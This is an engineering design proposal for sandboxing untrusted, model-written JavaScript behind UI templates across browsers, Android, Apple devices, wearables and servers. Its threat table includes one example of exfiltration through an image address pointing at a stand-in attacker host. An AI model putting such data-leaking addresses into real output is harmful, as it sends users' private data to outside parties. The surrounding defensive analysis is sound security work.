# Where should code behind a Craft template run?

Status: proposal, 23 December 2026. The browser version is [built and measured](#what-we-measured) in Chromium on a server. Everything about phones, watches and glasses is desk research. Sources were checked on 23 December 2026. The NVD entries and WebKit bug 273824 were seen only as search extracts.

## The answer

Run the code as JavaScript in one small interpreter, QuickJS, compiled once to WebAssembly (Wasm). Ship that same file everywhere. Put it inside the strongest separate process each platform offers. Where a platform offers no separate process, don't run the code there: run it on the phone or on a server, and send the result.

The code gets JSON in and gives JSON out. It can't draw, open a network connection or read a file. It can only ask the app to run a function the app has granted, and the app checks every request.

One rule follows from the evidence: **untrusted code never runs in the app's own process.** On 21 December 2026 a [security notice](https://rustsec.org/advisories/RUSTSEC-2026-0709.html) described memory bugs in QuickJS that under 300 bytes of ordinary JavaScript can reach. It says that for an app running such code in its own process, a bug like this is "a full escape", and that bugs of this kind were used in a real attack on a production service in December 2026. Web pages are the one exception: some browsers don't give the sandbox its own process, as [explained below](#browsers).

| Where the app runs     | Run the code in                                                  | If that isn't available                      | Confidence                                   |
| ---------------------- | ---------------------------------------------------------------- | -------------------------------------------- | -------------------------------------------- |
| Desktop browser        | a worker inside an invisible, sandboxed iframe                   | server                                       | high in Chrome; medium in Safari and Firefox |
| Mobile browser         | the same                                                         | server, for code you trust least             | medium: often no separate process            |
| Android phone, tablet  | Google's `JavaScriptSandbox`, a separate process                 | our own isolated Android service             | high                                         |
| iPhone, iPad           | an invisible web view (`WKWebView`), which has its own process   | server                                       | medium: background limits and App Review     |
| Android TV, XR headset | as on an Android phone, after a support check                    | our own isolated service, or server          | medium: not confirmed on devices             |
| Vision Pro             | as on iPhone                                                     | server                                       | medium                                       |
| Wear OS watch          | the paired phone or a server                                     | our own isolated service, if offline matters | medium                                       |
| Apple Watch            | the paired iPhone or a server                                    | none                                         | low: nothing suitable on the watch           |
| Apple TV               | server                                                           | none                                         | low: no web view, and no confirmed helper    |
| Android XR glasses     | the phone; the glasses screen is already driven by the phone app | server                                       | high on the design, untested                 |
| Meta display glasses   | the phone; it sends whole screens to the glasses                 | server                                       | high on the design, untested                 |

Flutter, SwiftUI, Compose, React Native and Lynx apps don't change the table. Each needs a thin plugin over the Android or Apple host. The code must not run in the JavaScript engine that React Native or Lynx already uses for the app.

The weakest points are Apple's review rules, Apple Watch and Apple TV, and phone browsers. They are covered below.

## What we measured

[`browser/`](browser/) has a working version for browsers. A search screen is drawn by a Craft template, and untrusted code fills it. To try it, with Rust and Node installed:

```sh
rustup target add wasm32-unknown-unknown
craft-engine/web/build.sh
cd research/craft_sandbox/browser
npm install
npm run demo
```

![The demo: untrusted code on the left, and the native-looking result on the right](browser/demo.png)

Times are medians in milliseconds, in Chromium 159 on an x86-64 Linux server that was also busy with other work. A phone will be several times slower. Both columns use the same worker in the same frame.

| Measure                                 | QuickJS in Wasm | Browser's own engine | Target |
| --------------------------------------- | --------------- | -------------------- | ------ |
| New sandbox to first result             | 49              | 19                   | 300    |
| One event with 1 KB of data             | 0.4             | 0.1                  | 16     |
| One event with 50 KB of data            | 5.0             | 1.0                  |        |
| One event that calls a granted function | 0.4             | 0.2                  | 3      |
| Sort and filter 1,000 rows              | 8.3             | 1.4                  | 50     |
| A loop of 1 million steps               | 66              | 5.5                  |        |
| Endless loop: time until it is stopped  | 147             | 328                  | 300    |
| Memory bomb: time until it is stopped   | 349             | 422                  | 1,000  |
| Download with gzip                      | 265 KB          | 0.5 KB               | 300 KB |

1. **QuickJS is 6 to 12 times slower, and still fast enough here.** Handling an event takes well under a frame. Heavy computing would be a problem, and belongs in a granted function or on a server.
2. **Nothing got out.** We tried 15 ways to reach the network, storage, the page or a function that wasn't granted, with each engine. No request reached the server. In QuickJS most failed because the function doesn't exist. In the browser's own engine they exist, and the frame's policy blocked them.
3. **The app keeps working after an attack.** It drops the sandbox, starts a new one and goes on from the last good state.

`npm run measure` repeats all of this and writes [`browser/results.csv`](browser/results.csv). It tests the attacks we thought of, so it isn't a security review.

## Why one interpreter, and why inside a process

There are two honest options.

A. Use each platform's own engine: V8 on Android, WebKit on iPhone, the browser's engine on the web.

B. Use one interpreter everywhere, inside the same processes.

| Question                   | A. Platform engines                                        | B. QuickJS in Wasm                                                   |
| -------------------------- | ---------------------------------------------------------- | -------------------------------------------------------------------- |
| Same behaviour everywhere  | the language is standard; globals, dates and limits differ | same engine, same globals, same limits                               |
| Speed                      | fast, usually with a JIT                                   | 6 to 12 times slower in our browser test                             |
| Size                       | nothing to ship                                            | about 230 to 250 KB compressed                                       |
| Memory limit               | Android has one; browsers and web views offer none         | one setting, the same everywhere                                     |
| Infinite loops             | stop the worker or the process                             | the interpreter stops itself; the worker and process are still there |
| Unwanted browser functions | must be blocked one by one                                 | not there to begin with                                              |
| If the engine has a bug    | the process must hold                                      | Wasm must fail first, then the process must hold                     |
| Who ships security fixes   | the platform, quickly                                      | us, in every app release                                             |

B is the recommendation, for three reasons.

1. It gives two walls. A QuickJS bug damages only the interpreter's own Wasm memory. The attacker then needs a second bug in the browser engine, and a third in the process sandbox.
2. The safest list of functions is an empty one. A worker or web view starts with `fetch`, storage and more, and we would have to remove each. QuickJS starts with none. [Figma](https://www.figma.com/blog/how-we-built-the-figma-plugin-system/) moved to a JavaScript engine compiled to Wasm after a [flaw was reported](https://www.figma.com/blog/an-update-on-plugin-security/) in its earlier in-page sandbox.
3. One set of limits can be tested once. A template's logic then behaves the same in the preview, on the phone and on the server.

The cost is speed and upkeep. Our earlier test found QuickJS 18 to 98 times slower than Dart at expanding templates ([decision](../craft_engine_bench/DECISION.md)). That ruled it out as the Craft engine. Event handlers do much less work, and in our browser test it was fast enough. Phones are still to be measured. Keep the message format independent of the engine so that A can replace B on any platform that misses the targets below.

A third option, QuickJS in Wasm in an interpreter such as wasmi, all in the app's process, isn't good enough alone. It has two walls, but both are our code, and both kinds have had memory bugs (see [portable interpreters](#portable-interpreters)). It would also be slower again.

## How it works

1. The app creates the sandbox, loads the interpreter and passes in the code, the data and the list of granted functions.
2. A user taps something. Craft reports an event, as it does today ([patch format](../../craft-engine/docs/patch-format.md)).
3. The app sends the event and the current state to the sandbox.
4. The code may ask for a granted function. The app checks the request, runs it and replies.
5. The code returns new state and new `data`. The app checks the size and shape, then calls the engine's `render` with that `data`.
6. The Craft engine works out the patch and native views change.

The sandboxed code never sees a view, a handler id or a patch. The engine and the template stay in the app.

### The one capability API

The code exports one function:

```ts
export async function handle(input: {event: Event; state: Json; data: Json}, host: Granted) {
  const flights = await host.searchFlights({to: input.event.arguments.city});
  return {state: {flights}, data: {rows: flights.slice(0, 5)}};
}
```

Six messages cross the wall, all JSON, all with a version and an id: `start`, `event`, `result`, `call`, `reply` and `stop`. The rules are the same on every platform:

1. **Nothing by default.** The app lists each granted function with a schema for its arguments and its reply.
2. **Functions, not access.** Grant `searchFlights`, never `fetch(url)`. The app adds the login token itself, so the code never holds one. [Cloudflare](https://developers.cloudflare.com/dynamic-workers/usage/egress-control/) uses the same pattern.
3. **The app checks both directions.** Treat every message as hostile, even one that looks like it came from our own interpreter.
4. **State is returned, not kept.** The app can then stop the sandbox at any time, restart it, or move it to a server.
5. **Limits are part of the grant:** time per event, memory, message size and depth, and calls per event and per minute.
6. **Actions with consequences need the user.** Payment, sending and deleting go through a confirmation the app draws, not the template.
7. **Data stays data.** The engine already stops a `$` key in data from passing for a handler or a node.
8. **Source code only.** Never load compiled QuickJS bytecode from outside. The project says doing so is ["equivalent to executing untrusted native code"](https://github.com/quickjs-ng/quickjs/blob/master/SECURITY.md).

Generate TypeScript types from the granted schemas and give them to the model that writes the code. [Cloudflare's code mode](https://blog.cloudflare.com/code-mode/) works this way. Strip the types on the server, so the device receives plain JavaScript.

## What must be prevented, and what stops it

| Threat                                    | First defence                                          | Second defence                                       | What remains                                                        |
| ----------------------------------------- | ------------------------------------------------------ | ---------------------------------------------------- | ------------------------------------------------------------------- |
| Sending private data out                  | no network in the interpreter                          | browser policy and process sandbox                   | granted functions, and **image or link addresses in returned data** |
| Stealing logins                           | tokens never enter the sandbox                         | separate origin and process                          | a granted function that returns too much                            |
| Fake screens                              | code returns only `data`; the app chooses the template | app-drawn confirmations; a label for outside content | the text itself can lie                                             |
| Infinite loop, memory bomb                | interpreter's time and memory limits                   | stop the worker, then the process                    | battery use just below the limits                                   |
| Escape through an engine bug              | Wasm memory                                            | the process sandbox                                  | a chain of bugs; on mobile web the second wall may be missing       |
| Misusing a granted function               | schemas, limits, consent                               | logs, and a way to switch code off remotely          | a grant that was too broad: this is the most likely real failure    |
| Timing attacks                            | separate process; coarse clock in the interpreter      | don't put secrets in the sandbox                     | shared processes on mobile web                                      |
| Huge or odd output that breaks the engine | size, depth and schema checks                          | the Rust engine's own limits                         | decoder bugs                                                        |

The image case is easy to miss. If the code returns `https://attacker.example/?q=<private data>` as a picture address, the app's own image view sends the data out. The app must allow images and links only from listed hosts, or fetch them through its own server.

## What not to use as a wall

1. **A plain web worker.** It is a thread, not a sandbox. Workers can call [`fetch`, IndexedDB and `importScripts`](https://developer.mozilla.org/en-US/docs/Web/API/Web_Workers_API/Using_web_workers), and run with the page's origin, so they act as the logged-in user. They are, in general, not covered by the page's content policy either.
2. **An iframe with both `allow-scripts` and `allow-same-origin` on the app's own origin.** [MDN](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe) says the frame can then remove its own sandbox.
3. **ShadowRealm.** It is at [stage 2.7](https://github.com/tc39/proposal-shadowrealm), so it isn't a finished standard, and it shares the page's process.
4. **SES compartments** alone. The project says its boundary is [finer than a process or thread](https://github.com/endojs/endo/tree/master/packages/ses) and that it combines well with coarser ones. It doesn't stop an infinite loop.
5. **`WKContentWorld`.** Apple describes it as [a namespace](https://developer.apple.com/documentation/webkit/wkcontentworld) to prevent conflicts between scripts. It isn't a security feature.
6. **JavaScriptCore, Hermes, V8 or native QuickJS in the app's process.** One memory bug gives the attacker everything the app has.
7. **Two isolates in one Android sandbox**, for code from two different authors. Google calls the wall between isolates ["weak"](https://developer.android.com/develop/ui/views/layout/webapps/jsengine).
8. **A hidden Android `WebView` in an app that has other web views.** They share [one renderer process](https://chromium.googlesource.com/chromium/src/+/HEAD/android_webview/renderer/README.md) unless each has its own profile.

## Platform by platform

### Browsers

Use an invisible iframe with `sandbox="allow-scripts"`. Without `allow-same-origin`, it gets an origin of its own that [always fails the same-origin check](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe), so it can't read the app's cookies or storage. Start a worker inside it, and run QuickJS in that worker.

1. **Block the network.** Use a policy of `default-src 'none'`, allowing only our own script, the worker and [`'wasm-unsafe-eval'`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/script-src). A worker made from a `blob:` address [inherits the policy](https://developer.mozilla.org/en-US/docs/Web/API/Web_Workers_API/Using_web_workers#content_security_policy).
2. **Block navigation.** `connect-src 'none'` doesn't stop a frame from sending data out by navigating itself. The page around it must set `frame-src`. Our [`@a2ui/sandbox`](../../typescript/utilities/sandbox/README.md) package already does this and should be the starting point. Code inside QuickJS can't navigate at all, so this is a second line.
3. **WebRTC** has its own [`webrtc` directive](https://www.w3.org/TR/CSP3/#directive-webrtc). We didn't check which browsers support it.
4. **Stop loops.** Use the interpreter's interrupt first. If there is no reply, call [`worker.terminate()`](https://developer.mozilla.org/en-US/docs/Web/API/Worker/terminate), which stops the worker at once. The iframe's own thread stays free because the code isn't on it.
5. **Cap memory.** We found no standard way to limit a worker's JavaScript memory. QuickJS has [a memory limit](https://github.com/justjake/quickjs-emscripten), and the Wasm memory has a maximum.

Whether the iframe gets its own process depends on the browser:

| Browser         | Is a sandboxed iframe in a separate process?                                                                                                                                                                             |
| --------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Chrome, desktop | Yes, [since version 127](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/process_model_and_site_isolation.md)                                                                                                 |
| Chrome, Android | Only if the page around it uses partial site isolation, which needs about 2 GB of memory and covers some sites (same document)                                                                                           |
| Safari          | Not by default in the source: `SiteIsolationEnabled` is [marked unstable and off](https://github.com/WebKit/WebKit/blob/main/Source/WTF/Scripts/Preferences/UnifiedWebPreferences.yaml). Not checked in a shipped Safari |
| Firefox         | Apparently not: the [bug](https://bugzilla.mozilla.org/show_bug.cgi?id=961689) for it is still open                                                                                                                      |

So in Safari, Firefox and much of mobile Chrome, the walls are the origin check and Wasm, not a process. That is reasonable for AI-written code behind the user's own request. For code from unknown third parties in a page that handles money or health data, run it on a server.

Plain Wasm modules, without an interpreter, are also safe to run here. They suit logic compiled ahead of time from Rust or similar. They don't suit code a model writes on demand, because something must compile it first.

### Android

[`androidx.javascriptengine`](https://developer.android.com/develop/ui/views/layout/webapps/jsengine) is the best fit of any platform.

1. **Process.** The code runs in an isolated process used only by this app. Google's reference says this ["provides a security boundary between the calling app and the JavaScript execution environment"](https://developer.android.com/reference/androidx/javascriptengine/JavaScriptSandbox).
2. **Status.** [Version 1.1.1](https://developer.android.com/jetpack/androidx/releases/javascriptengine) is stable (23 September 2026). It added message ports in the 1.1 line. 1.2.0-alpha01 is from 18 November 2026.
3. **Requirements.** API 26 or later and a WebView that supports it. Google gives no minimum WebView version, so call `isSupported()` and check each feature at run time.
4. **One sandbox per app** still applies to the stable call. If another library in the app already holds it, ours fails. 1.2.0-alpha01 adds shared and dedicated sandboxes on API 29 and later. Use a dedicated one for each author.
5. **Limits.** It has a heap limit. We found no built-in time limit: the app waits with a timeout, then closes. Closing an isolate stops its code only where `JS_FEATURE_ISOLATE_TERMINATION` is present. Closing a dedicated sandbox ends the process at once.
6. **Wasm** is supported where `JS_FEATURE_WASM_COMPILATION` is present, so the shared QuickJS file can run here. If it is absent, use the fallback.

The fallback is our own service with [`android:isolatedProcess="true"`](https://developer.android.com/guide/topics/manifest/service-element#isolated), which runs in a process "isolated from the rest of the system" with "no permissions of its own". It would hold native QuickJS. That is one wall rather than two, but it is a strong one, and it needs no WebView. [`bindIsolatedService`](https://developer.android.com/reference/android/content/Context) can start one instance per author.

**Other Android devices:**

1. **Wear OS** has [no WebView](https://developer.android.com/develop/ui/views/layout/webapps/managing-webview). `JavaScriptSandbox` is supplied by WebView, so expect it to be missing too. Only our own service could work there.
2. **Android TV** must include WebView under the [compatibility rules](https://source.android.com/docs/compatibility/17/android-17-cdd) (section 3.4.1/T-0-1). Those rules don't mention `JavaScriptSandbox`.
3. **Android XR headsets** run full apps. We found no statement either way about WebView or `JavaScriptSandbox`.

**Google Play** [bans](https://support.google.com/googleplay/android-developer/answer/9888379) downloading executable code "such as dex, JAR, .so files". The ban "does not apply to code that runs in a virtual machine or an interpreter where either provides indirect access to Android APIs". Interpreted code loaded at run time "must not allow potential violations of Google Play policies". This design fits that wording.

### iPhone, iPad and other Apple devices

There are four candidates.

1. **Hidden `WKWebView`: use this first.** Web content runs in [a separate process](<https://developer.apple.com/documentation/webkit/wknavigationdelegate/webviewwebcontentprocessdidterminate(_:)>). Apple patches it with the system, and it can load the same bundle as the browser. The problems:
   1. A web view outside a window is [suspended by default](https://developer.apple.com/documentation/webkit/wkpreferences/inactiveschedulingpolicy-swift.property). iOS 17 added a setting to change that. Nothing will run while the app itself is suspended.
   2. The system can end the process at any time, so rebuilding from saved state must be routine.
   3. We found no public call to end the process or cap its memory. We rely on the worker and the interpreter's limits.
   4. Use non-persistent storage, a rule list that blocks all loads, and no app login cookies.
   5. In Lockdown Mode, WebAssembly is reported not to work in app web views ([WebKit bug](https://bugs.webkit.org/show_bug.cgi?id=273824)). Use the server for those users.
2. **Enhanced Security helper extension: prototype this next.** iOS 26 lets an app ship [a helper](https://developer.apple.com/documentation/xcode/creating-enhanced-security-helper-extensions) that runs in its own process, in a sandbox that "restricts access to most system services and frameworks". On paper this is the best Apple answer. But it needs iOS 26, every customer must add an extension target to their app, and a [developer reports](https://developer.apple.com/forums/thread/852862) a 35 MB memory limit. We could read only a search extract of that report.
3. **JavaScriptCore in the app: don't use it.** It has no process wall. The call that limits run time, `JSContextGroupSetExecutionTimeLimit`, is in a [private header](https://github.com/WebKit/WebKit/blob/main/Source/JavaScriptCore/API/JSContextRefPrivate.h), and guideline 2.5.1 says apps "may only use public APIs". We found no public memory limit. Ordinary apps don't get the [Apple-only entitlement](https://support.apple.com/en-mk/guide/security/sec15bfe098e/web) that a JIT needs, so it should run without one.
4. **BrowserEngineKit: not available to us.** It is for [browser apps](https://developer.apple.com/documentation/browserenginekit) that hold a special entitlement.

What each Apple platform documents:

| Platform | JavaScriptCore | Web view | Enhanced Security helper                                                                                                                                                                                                                                       |
| -------- | -------------- | -------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| iOS      | yes            | yes      | 26.0                                                                                                                                                                                                                                                           |
| visionOS | yes            | yes      | not listed                                                                                                                                                                                                                                                     |
| tvOS     | yes            | no       | not listed                                                                                                                                                                                                                                                     |
| watchOS  | no             | no       | Apple's pages disagree: [one](https://developer.apple.com/documentation/xcode/enabling-enhanced-security-for-your-app) lists watchOS, the [API page](https://developer.apple.com/documentation/extensionfoundation/appextensionpoint/enhancedsecurity) doesn't |

Do not plan on running untrusted code on Apple Watch or Apple TV.

#### Apple's rules

This is the largest risk that isn't technical. Quotes are from the [App Review Guidelines](https://developer.apple.com/app-store/review/guidelines/), last updated 16 October 2026, and the [license agreement](https://developer.apple.com/support/terms/apple-developer-program-license-agreement/).

1. **Guideline 2.5.2:** apps may not "download, install, or execute code which introduces or changes features or functionality of the app, including other apps."
2. **Guideline 4.7** allows "certain software that is not embedded in the binary, specifically HTML5 and JavaScript mini apps and mini games, streaming games, chatbots, and plug-ins."
3. **4.7.2:** "Your app may not extend or expose native platform APIs or technologies to the software without prior permission from Apple."
4. **4.7.3:** no sharing of data or privacy permissions with an individual piece of software "without explicit user consent in each instance."
5. **4.7.4:** "You must provide an index of software and metadata available in your app."
6. **License agreement:** "Interpreted code may be downloaded to an Application but only so long as such code: (a) does not change the primary purpose of the Application", (b) "does not bypass signing, sandbox, or other security features of the OS" and (c) doesn't create a store for other applications.

Our reading, which is not legal advice: small logic behind a card, in an app whose purpose doesn't change, is defensible. Third-party code offered to users looks like 4.7, with an index, consent and age rules. Granted functions that wrap native features, such as location or contacts, may need Apple's permission under 4.7.2. Functions that call the app's own service are safer.

The rules are being enforced. In March 2026 Apple [held back updates](https://www.macrumors.com/2026/03/18/apple-blocks-updates-for-vibe-coding-apps/) to Replit and Vibecode and pointed to 2.5.2. The report says Apple seemed to object to showing generated apps in an embedded web view. Ask App Review before building on this.

JavaScript also helps here. Apple's [mini apps program](https://developer.apple.com/programs/mini-apps-partner/) covers code "written in HTML5 or JavaScript, or another language approved by Apple".

### Glasses, watches and the bridge

The phone runs the sandbox and the Craft engine, and the small device only shows the result.

1. **Android XR glasses.** The glasses screen is an activity that [runs within the phone's existing app](https://developer.android.com/develop/xr/jetpack-xr-sdk/glasses/first-activity) and is projected. The Android recipe applies unchanged. The library is still an alpha (1.0.0-alpha14).
2. **Meta Ray-Ban Display, from a phone app.** The [Device Access Toolkit](https://wearables.developer.meta.com/docs/develop/dat/display-overview/) sends a layout over Bluetooth. Each send "replaces the entire display. There is no partial update mechanism", and the glasses keep no state. So Craft patches can't be sent as they are. The phone must keep the full tree and send a whole view, using only Meta's components. Meta's [FAQ](https://developers.meta.com/wearables/faq/) says version 1.0 began rolling out on 30 September 2026.
3. **Meta Ray-Ban Display, as a web app.** Meta also allows [web apps](https://wearables.developer.meta.com/docs/develop/webapps/build/) that run on the glasses in a Chromium-based browser. The browser recipe may work there. Meta's page doesn't confirm Wasm or workers.
4. **Watches.** Run the code and the engine on the phone or server, and send patches or `data`. Send `data` when the watch has the Craft engine, because it is smaller and works with local interactions. Send patches when it doesn't.

The bridge has a cost: every tap that needs logic waits for a radio, and nothing works when the phone is away. Keep simple interactions, such as opening a panel, in the template's own local state.

### Server

A server is the fallback for every row in the table, and the best place for code nobody has reviewed.

1. **[Cloudflare Dynamic Workers](https://developers.cloudflare.com/dynamic-workers/)** load code at run time, can be cut off from the network with `globalOutbound: null`, and take [limits](https://developers.cloudflare.com/dynamic-workers/usage/limits/) such as `cpuMs: 10`. Cloudflare says an isolate starts in ["a handful of milliseconds"](https://blog.cloudflare.com/code-mode/). This is the closest match to our contract.
2. **V8 isolates we host ourselves** aren't the same thing. Cloudflare [says](https://developers.cloudflare.com/workers/reference/security-model/) that local `workerd` doesn't include all of its protections.
3. **[Firecracker](https://github.com/firecracker-microvm/firecracker) and [gVisor](https://gvisor.dev/docs/architecture_guide/security/)** isolate whole programs. Use them if the code needs Python or packages. They are more than an event handler needs.
4. **Deno** permissions aren't enough alone. Its [own guide](https://docs.deno.com/runtime/fundamentals/security/) says to use "more than one layer of defense" for untrusted code.

## Portable interpreters

The language matters as much as the engine. Models write JavaScript well, and store rules name it. Our view, not a measurement, is that Luau, Rhai and Starlark would need more prompting and more retries.

| Engine                                                | Time and memory limits                                                                                                     | State of the project                         | Security record and stance                                                                                                                                                                                       | Verdict                                |
| ----------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------- |
| [QuickJS](https://bellard.org/quickjs/)               | both                                                                                                                       | active; last release 4 June 2026             | [CVE-2025-62490](https://nvd.nist.gov/vuln/detail/CVE-2025-62490) and [62491](https://nvd.nist.gov/vuln/detail/CVE-2025-62491), fixed in September 2025                                                          | candidate, in Wasm                     |
| [quickjs-ng](https://github.com/quickjs-ng/quickjs)   | [both](https://github.com/quickjs-ng/quickjs/blob/master/quickjs.h)                                                        | active; memory fixes landed 15 November 2026 | several 2026 CVEs, such as [CVE-2026-1144](https://nvd.nist.gov/vuln/detail/CVE-2026-1144). It [no longer accepts private reports or issues CVEs](https://github.com/quickjs-ng/quickjs/blob/master/SECURITY.md) | candidate, in Wasm; we must track it   |
| [Hermes](https://github.com/facebook/hermes)          | not checked                                                                                                                | active, tied to React Native releases        | [CVE-2020-1911](https://nvd.nist.gov/vuln/detail/CVE-2020-1911) applies only if an app runs untrusted JavaScript, and "most React Native applications are not affected"                                          | no                                     |
| [Boa](https://github.com/boa-dev/boa) (Rust)          | not checked                                                                                                                | 0.22, August 2026                            | one advisory found (2024)                                                                                                                                                                                        | watch it: memory-safe language         |
| [Luau](https://luau.org/sandbox)                      | can be interrupted; says it gives [no guarantee](https://github.com/luau-lang/luau/blob/master/SECURITY.md) that code ends | backed by Roblox                             | the best stance here: escapes count as vulnerabilities and there is a paid bounty                                                                                                                                | best engine, wrong language            |
| [Rhai](https://rhai.rs/book/safety/index.html)        | both                                                                                                                       | 1.27, October 2026                           | designed against resource abuse; one stack overflow advisory (2024)                                                                                                                                              | no: unfamiliar language                |
| [Starlark](https://github.com/facebook/starlark-rust) | heap limit is checked only [now and then](https://docs.rs/starlark/latest/starlark/eval/struct.Evaluator.html)             | 0.14, November 2026                          | built for build files                                                                                                                                                                                            | no                                     |
| [CEL](https://github.com/cel-expr/cel-spec)           | always ends: linear time, not Turing-complete                                                                              | several implementations                      | safest by design                                                                                                                                                                                                 | good for one-line rules, not for logic |

Wasm interpreters, for places where there is no browser engine:

| Runtime                                                                | Notes                                                                                                                                                                                                                                                                                                                                 |
| ---------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [wasmi](https://github.com/wasmi-labs/wasmi)                           | The best fit of these: Rust, instruction limits, two audits, 2.0.6 on 11 December 2026. It still had a critical [use-after-free](https://github.com/wasmi-labs/wasmi/security/advisories/GHSA-g4v2-cjqp-rfmq) in versions up to 1.0.0 (December 2025).                                                                                |
| [Wasmtime with Pulley](https://docs.wasmtime.dev/examples-pulley.html) | Has a serious security process, but is bigger, and its database shows [dozens of advisories in 2026](https://rustsec.org/packages/wasmtime.html). Many come from close checking and don't concern Pulley. Its [support tiers](https://docs.wasmtime.dev/stability-tiers.html) say Pulley needs more fuzzing.                          |
| [WAMR](https://github.com/bytecodealliance/wasm-micro-runtime)         | Tiny (about 59 KB for its fast interpreter on a small ARM chip), but in C. [CVE-2025-64713](https://nvd.nist.gov/vuln/detail/CVE-2025-64713) affected that interpreter, and a [2026 report](https://red.anthropic.com/2026/cvd/findings/ANT-2026-P7DSVPH6) describes a heap overflow in its system-call layer, which we wouldn't use. |
| [wasm3](https://github.com/wasm3/wasm3)                                | In "a minimal maintenance phase". Don't use it.                                                                                                                                                                                                                                                                                       |

On size: the published [quickjs-emscripten](https://github.com/justjake/quickjs-emscripten) 0.32.0 Wasm files are 503 KB (QuickJS) and 529 KB (quickjs-ng), or 231 KB and 247 KB with gzip. That is larger than the 150 KB web budget for the Craft engine, so load it only when a template has code.

Don't ship that package as it is. It says it ["has not been audited"](https://github.com/justjake/quickjs-emscripten), and version 0.32.0 is from February 2026, before the November fixes in quickjs-ng. Build our own file from a pinned commit, with only the language features we need, fuzz it, and plan for updates. Choosing between the two QuickJS lines is open. The recommendation for the prototype is quickjs-ng, because its fixes are public and frequent. If its reporting policy worries the security reviewers, use Bellard's.

## Prior art worth copying

1. **[Cloudflare code mode](https://blog.cloudflare.com/code-mode/):** turn tool schemas into a typed API, let the model write code against it, give the sandbox no network, and create a new sandbox each time.
2. **[Figma](https://www.figma.com/blog/how-we-built-the-figma-plugin-system/):** an engine in Wasm, a small reviewed layer between it and the app, and an interface that lets the engine be swapped. Figma did swap it.
3. **[Shopify Functions](https://shopify.dev/docs/api/functions/latest):** JSON in, JSON out, no clock, no random numbers, and a fixed budget of 11 million instructions. Adopt the fixed budget. Offer time and random numbers as granted functions.
4. **[Shopify's remote rendering](https://shopify.engineering/remote-rendering-ui-extensibility):** third-party code describes the UI and the host draws it. The post says they used web workers on the web, web views on Android and JavaScriptCore on iOS. Craft is stricter: the code returns only data.
5. **[MCP Apps](https://github.com/modelcontextprotocol/ext-apps/blob/main/specification/2026-01-26/apps.mdx):** web hosts must use an outer frame on a different origin, with `connect-src 'none'` unless a server declares hosts. Our `@a2ui/sandbox` package implements it.
6. **WeChat mini programs:** logic runs on one thread and views on another, with native code passing messages. This split has worked at a very large scale. We saw this only in search extracts of WeChat's documentation, because the page didn't load.
7. **[Callstack's React Native sandbox](https://www.callstack.com/blog/running-multiple-instances-of-react-native-in-sandbox):** separate JavaScript runtimes with a list of allowed modules. The post describes separate runtimes, not separate processes, so it doesn't meet our rule.

## Build and measure first

Build one HTML and Wasm bundle and one test program with a granted `echo` function. Run it in Chrome, Safari, a hidden `WKWebView`, `JavaScriptSandbox` and a Dynamic Worker. Then compare with the platform's own engine in the same process. Use a low-end Android phone and an older supported iPhone, in release builds.

The targets are proposals to argue with, not predictions.

| Measure                                                                                 | Target              |
| --------------------------------------------------------------------------------------- | ------------------- |
| 1. Cold start: nothing running, to first result                                         | under 300 ms        |
| 2. Warm start: process ready, new interpreter and 10 KB of code                         | under 30 ms         |
| 3. One event, 1 KB and 50 KB of JSON, typical and slowest 5%                            | under 16 ms at 1 KB |
| 4. One granted call, there and back                                                     | under 3 ms          |
| 5. Work: sort and filter 1,000 rows, against the platform's engine                      | under 50 ms         |
| 6. Memory: added to the app, and in the other process, idle and busy                    | under 40 MB in all  |
| 7. Download and installed size                                                          | under 300 KB        |
| 8. Infinite loop: time until stopped by the interpreter, the worker, and the process    | 100 ms, 300 ms, 1 s |
| 9. Memory bomb: does the app survive, and how long until the next event works           | survives, under 1 s |
| 10. Recovery after the system ends the process, and after background and return         | no lost state       |
| 11. App smoothness: dropped frames while the sandbox is busy                            | none added          |
| 12. Battery and heat over 10 minutes of one event per second                            | record only         |
| 13. How often a model's code runs correctly first time, in JavaScript with typed grants | record only         |

Check these facts on real devices at the same time:

1. Which phones have `JavaScriptSandbox`, with Wasm, heap limit, termination and message ports. Also check a TV and an XR headset.
2. Whether Android's heap limit counts Wasm memory.
3. Whether a hidden `WKWebView` keeps running with the iOS 17 setting, and whether removing it ends its process.
4. The iOS helper: its real memory limit, whether it blocks the network, whether QuickJS runs in it, and how fast it can be ended while stuck in a loop.
5. An escape test: try `fetch`, storage, navigation, WebRTC, large messages and forged replies from inside each sandbox.

If event round trips miss the target on one platform, try the platform's own engine there, inside the same process and behind the same messages. If the hidden web view fails on iPhone, try the helper. If both fail, use the server on iPhone.

### Suggested order

1. Browser and `WKWebView`, which share a bundle.
2. `JavaScriptSandbox`, then the isolated service.
3. A question to App Review, sent now, because the answer can take the longest and could change the plan.
4. The server version, using the same messages.
5. The bridge to one pair of glasses.

## What we could not verify

1. **Minimum WebView version** for `JavaScriptSandbox`. Google's pages don't state one.
2. **`JavaScriptSandbox` on Wear OS, Android TV and Android XR headsets.** Wear OS is inferred from the missing WebView. No page names the others.
3. **The iOS helper's memory limit and network access,** and whether it works on watchOS.
4. **Safari's shipped behaviour** for sandboxed iframes. We read the source defaults, not a release note.
5. **Firefox's current state.** We read a bug that was last updated about a year ago.
6. **JavaScriptCore without a JIT** in ordinary apps. Apple's security guide says writable and executable memory needs an Apple-only entitlement. We found no page that says this of JavaScriptCore directly.
7. **Lockdown Mode's effect on Wasm** in app web views. The source is a WebKit bug from 2024.
8. **Wasm and workers in the browser on Meta's glasses.**
9. **How App Review would judge this design.** Only Apple can say.
10. **Limits in Hermes and Boa.** We didn't check them, because neither is recommended.

## Sources

Links are next to each claim. These are the ones the decision rests on:

